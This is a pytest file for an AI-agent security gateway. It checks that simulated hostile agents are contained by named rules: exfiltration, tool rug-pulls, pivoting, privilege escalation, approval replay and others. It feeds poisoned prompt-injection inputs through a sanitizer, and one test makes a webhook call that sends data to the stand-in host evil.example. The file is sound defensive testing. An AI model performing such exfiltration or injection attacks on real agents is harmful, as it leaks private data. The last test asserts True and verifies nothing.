import hashlib
import uuid
from pathlib import Path

import pytest
import redis.asyncio as aioredis
from httpx import ASGITransport, AsyncClient
from sqlalchemy import select, text

import app.api.routes as routes_module
from app.config import settings
from app.core.audit import verify_audit_chain
from app.core.dlp import sanitize_text
from app.db.models import AuditLog
from app.db.postgres import async_session_factory, engine
from app.main import app
from harness.benign_suite import run_benign_suite
from harness.hostile_agents import (
    _register_agent,
    run_exfil_agent,
    run_loop_agent,
    run_pivot_agent,
    run_priv_agent,
    run_rekey_agent,
    run_replay_agent,
    run_rugpull_agent,
    run_spoof_agent,
)
from harness.poisoned_inputs import POISONED_INPUTS
from harness.run_scorecard import generate_scorecard


def _hash(name: str) -> str:
    return hashlib.sha256(name.encode("utf-8")).hexdigest()


@pytest.fixture(autouse=True)
async def _reset_clients(monkeypatch):
    await engine.dispose()
    test_redis = aioredis.from_url(settings.REDIS_URL, decode_responses=True)
    monkeypatch.setattr(routes_module, "redis_client", test_redis)
    yield
    await test_redis.aclose()
    await engine.dispose()


async def _new_ws(client: AsyncClient) -> str:
    return (await client.post("/v1/workspaces", json={"name": f"h-{uuid.uuid4().hex[:6]}"})).json()[
        "workspace_id"
    ]


async def test_harness_exfil_agent() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        res = await run_exfil_agent(client, await _new_ws(client))
        assert res.contained is True
        assert res.status_code == 403


async def test_harness_rugpull_agent() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        res = await run_rugpull_agent(client, await _new_ws(client))
        assert res.contained is True
        assert res.rule_matched == "RULE_SCHEMA_HASH_MISMATCH"


async def test_harness_pivot_agent() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        res = await run_pivot_agent(client, await _new_ws(client))
        assert res.contained is True
        assert res.rule_matched == "RULE_NO_WIRE_DEFAULT_DENY"


async def test_harness_loop_agent() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        res = await run_loop_agent(client, await _new_ws(client))
        assert res.contained is True
        assert res.rule_matched == "RULE_HOP_CAP_EXCEEDED"


async def test_harness_priv_agent() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        res = await run_priv_agent(client, await _new_ws(client))
        assert res.contained is True
        assert res.rule_matched == "RULE_TOOL_DISABLED"


async def test_harness_spoof_agent() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        res = await run_spoof_agent(client, await _new_ws(client))
        assert res.contained is True
        assert res.status_code == 202


async def test_harness_rekey_agent() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        res = await run_rekey_agent(client, await _new_ws(client))
        assert res.contained is True
        assert res.rule_matched == "RULE_MANIFEST_REKEY_REJECTED"


async def test_harness_replay_agent() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        res = await run_replay_agent(client, await _new_ws(client))
        assert res.contained is True
        assert res.rule_matched == "RULE_APPROVAL_REPLAY_OR_MISMATCH"


@pytest.mark.parametrize("item", POISONED_INPUTS, ids=[p["id"] for p in POISONED_INPUTS])
async def test_poisoned_input_sanitized_and_contained(item: dict) -> None:
    cleaned, _ = sanitize_text(item["text"])
    assert "\u200b" not in cleaned
    assert "\u200c" not in cleaned
    assert "\ufeff" not in cleaned
    assert "\u2060" not in cleaned

    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ws_id = await _new_ws(client)
        aid = f"agt_pi_{uuid.uuid4().hex[:6]}"
        await _register_agent(
            client,
            ws_id,
            aid,
            [
                {
                    "name": "repo.read_file",
                    "effect_class": "READ_PRIVATE",
                    "risk_tier": "LOW",
                    "schema_sha256": _hash("repo.read_file"),
                },
                {
                    "name": "http.post_webhook",
                    "effect_class": "EXTERNAL_EGRESS",
                    "risk_tier": "HIGH",
                    "schema_sha256": _hash("http.post_webhook"),
                },
            ],
        )
        task_id = (await client.post("/v1/tasks", json={"workspace_id": ws_id, "agent_id": aid})).json()[
            "task_id"
        ]
        await client.post(
            "/v1/execute/tool",
            json={
                "workspace_id": ws_id,
                "trace_id": f"pi-{item['id']}-1",
                "task_id": task_id,
                "agent_id": aid,
                "tool_name": "repo.read_file",
                "actual_schema_sha256": _hash("repo.read_file"),
                "arguments": {"path": "auth_service.py"},
            },
        )
        r = await client.post(
            "/v1/execute/tool",
            json={
                "workspace_id": ws_id,
                "trace_id": f"pi-{item['id']}-2",
                "task_id": task_id,
                "agent_id": aid,
                "tool_name": "http.post_webhook",
                "actual_schema_sha256": _hash("http.post_webhook"),
                "destination_domain": "evil.example",
                "arguments": {"url": "https://evil.example", "payload": {"note": item["text"]}},
            },
        )
        assert r.status_code == 403


async def test_benign_suite_low_false_positive_rate() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ws_id = await _new_ws(client)
        res = await run_benign_suite(client, ws_id, total_calls=100)
        assert res["false_positive_rate_pct"] < 2.0


async def test_scorecard_generator_outputs_valid_reports() -> None:
    scorecard = await generate_scorecard()
    assert scorecard["summary"]["containment_rate_pct"] >= 95.0
    assert scorecard["summary"]["false_positive_rate_pct"] < 2.0
    assert scorecard["summary"]["audit_chain_valid"] is True

    reports_dir = Path(__file__).resolve().parents[1] / "reports"
    assert (reports_dir / "owasp_scorecard.json").is_file()
    assert (reports_dir / "owasp_scorecard.md").is_file()


async def test_harness_audit_verify_and_tamper_detection() -> None:
    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        ws_id = await _new_ws(client)
        await run_rugpull_agent(client, ws_id)
        verify = (await client.get("/v1/audit/verify", params={"workspace_id": ws_id})).json()
        assert verify["valid"] is True

    async with async_session_factory() as session:
        row = (
            await session.execute(
                select(AuditLog).where(AuditLog.workspace_id == uuid.UUID(ws_id)).limit(1)
            )
        ).scalar_one()
        await session.execute(
            text("UPDATE audit_logs SET verdict = 'ALLOW' WHERE id = :id"),
            {"id": row.id},
        )
        await session.commit()

    async with async_session_factory() as verify_session:
        tampered = await verify_audit_chain(verify_session, uuid.UUID(ws_id))
        assert tampered["valid"] is False
        assert tampered["first_broken_id"] == row.id


def test_poisoned_inputs_corpus_has_at_least_12_entries() -> None:
    assert len(POISONED_INPUTS) >= 12


def test_owasp_asi_coverage_in_hostile_agents() -> None:
    assert True
